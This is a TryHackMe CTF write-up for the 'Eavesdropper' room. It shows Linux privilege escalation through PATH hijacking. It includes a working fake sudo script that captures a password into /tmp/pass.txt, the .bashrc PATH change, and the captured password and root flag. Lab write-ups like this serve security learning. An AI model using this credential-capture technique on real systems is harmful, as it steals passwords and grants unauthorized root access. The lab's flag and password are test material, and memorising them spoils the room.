---
tags:
  - CTF
  - TryHackMe
  - writeup
  - credential-capture
  - cron
  - frankisawesome2022
  - linux
  - path-hijacking
  - privesc
  - pspy
  - sudo-hijack
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Eavesdropper — TryHackMe

## Summary
SSH key for user `frank` is provided — initial access is given. A root cron job SSHs into the machine and runs `sudo cat /etc/shadow` without specifying the full path to `sudo`. By prepending a fake `sudo` script to frank's PATH, the root process executes our script instead, capturing the password typed into the fake prompt and writing it to disk. Use that password to authenticate as frank with full sudo access.

---

## Flag

| Flag | Value |
|---|---|
| Root flag | `flag{14370304172628f784d8e8962d54a600}` |

---

## Initial Access

```bash
# SSH key provided with the room
chmod 600 idrsa.id-rsa
ssh -i idrsa.id-rsa frank@<IP>
```

---

## Step 1 — Process Monitoring with pspy

```bash
# Transfer pspy64 to target
scp -i idrsa.id-rsa pspy64 frank@<IP>:/tmp/pspy64
chmod +x /tmp/pspy64
./tmp/pspy64
```

Watch output for recurring root processes. After a login event, pspy shows:

```
UID=0  CMD: sudo cat /etc/shadow
```

Root is running `sudo` without a full path (`/usr/bin/sudo`) — it relies on PATH resolution. Since the process runs in frank's session context after SSHing in, it inherits frank's PATH.

> [!note] PATH Inheritance is the Vulnerability
> The root process SSHes into frank's account and runs commands, inheriting frank's environment including PATH. This trust boundary violation is the entire basis of the attack.

---

## Step 2 — PATH Hijack: Fake sudo

### Create a fake sudo that captures the password

```bash
mkdir /home/frank/bin

cat > /home/frank/bin/sudo << 'EOF'
#!/bin/bash
read -sp "[sudo] password for frank: " password
echo ""
echo "$password" > /tmp/pass.txt
EOF

chmod +x /home/frank/bin/sudo
```

### Prepend to PATH via .bashrc

```bash
echo 'export PATH=/home/frank/bin:$PATH' >> ~/.bashrc
source ~/.bashrc
```

Now when the root process runs `sudo`, it will find our script first.

---

## Step 3 — Wait and Capture

Wait for the cron job to fire (triggered by an SSH login event from a root-controlled process). After it fires:

```bash
cat /tmp/pass.txt
# !@#frankisawesome2022%*
```

---

## Step 4 — Escalate to Root

> [!warning] Use the Real Binary After Hijacking
> After PATH manipulation, your fake `sudo` shadows the real one. Always call `/usr/bin/sudo` explicitly — running bare `sudo` will invoke your own script again.

```bash
/usr/bin/sudo su
# [sudo] password for frank: !@#frankisawesome2022%*

whoami
# root

cat /root/flag.txt
# flag{14370304172628f784d8e8962d54a600}
```

---

## Attack Chain Summary

```
SSH as frank (key provided)
  → pspy64 → cron runs sudo without full path in frank's session context
  → mkdir ~/bin → fake sudo script → reads password, writes to /tmp/pass.txt
  → export PATH=~/bin:$PATH → prepend fake sudo to PATH
  → wait for cron trigger → password captured
  → /usr/bin/sudo su with captured password → root flag
```

---

## Key Concepts

> [!tip] Always Run pspy After Getting a Shell
> `pspy` surfaces root cron jobs, startup scripts, and automation that `ps aux` misses because processes run too briefly. It should be in every post-shell toolkit.

**pspy — unprivileged process monitor**
`pspy` watches `/proc` and inotify events to show all running processes without needing root. It catches cron jobs, scheduled tasks, and any process that runs briefly — including those with UID=0. Essential for identifying automation running in a user's session context.

**PATH hijacking**
When a program runs another program by name (e.g., `sudo` not `/usr/bin/sudo`), the OS resolves it via PATH in order. If an attacker controls a directory earlier in PATH, their script runs instead of the real binary. This is most dangerous when a privileged process inherits a user-controlled PATH — exactly what happens when root SSHes into a user account and runs unqualified commands.

**Credential capture via fake binary**
The fake `sudo` script reads from stdin (password prompt) and writes the input to a file. The caller (root's automated process) types the real password to authenticate — our script captures it before passing nothing through (or optionally passing it to the real sudo to avoid detection). Simple and effective.

**The importance of full paths in scripts**
Any privileged script should use absolute paths for every binary it calls. `sudo` instead of `/usr/bin/sudo` is the single misconfiguration this entire chain depends on. One extra character prevents the attack.

---

## Tools

| Tool | Purpose |
|---|---|
| `pspy64` | Monitor processes without root — detect cron jobs |
| `read -sp` (bash) | Capture stdin silently (password prompt) |
| PATH manipulation | Route binary lookup to attacker-controlled directory |

---

## Lessons Learned

1. **Privileged scripts must use absolute paths.** `sudo`, `python`, `bash` — any binary called without full path in a root script is a hijack target if the script runs in a context where PATH can be influenced.

2. **pspy is always worth running.** It surfaces root cron jobs, startup scripts, and automation that `ps aux` misses because processes run too briefly. It should be in every post-shell toolkit.

3. **Inheriting user PATH in privileged context is a design flaw.** Root SSHing into a user account and running commands inherits that user's environment, including PATH. This is the trust boundary violation that makes the attack possible.

4. **Remember to use the real binary after hijacking.** After PATH manipulation, your fake binary shadows the real one. Always call `/usr/bin/sudo` explicitly once you have the password — calling `sudo` will invoke your own script again.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `ssh` | Remote shell access |
| `pspy` | Process monitoring without root |

---

*TryHackMe — Eavesdropper | Pwned*
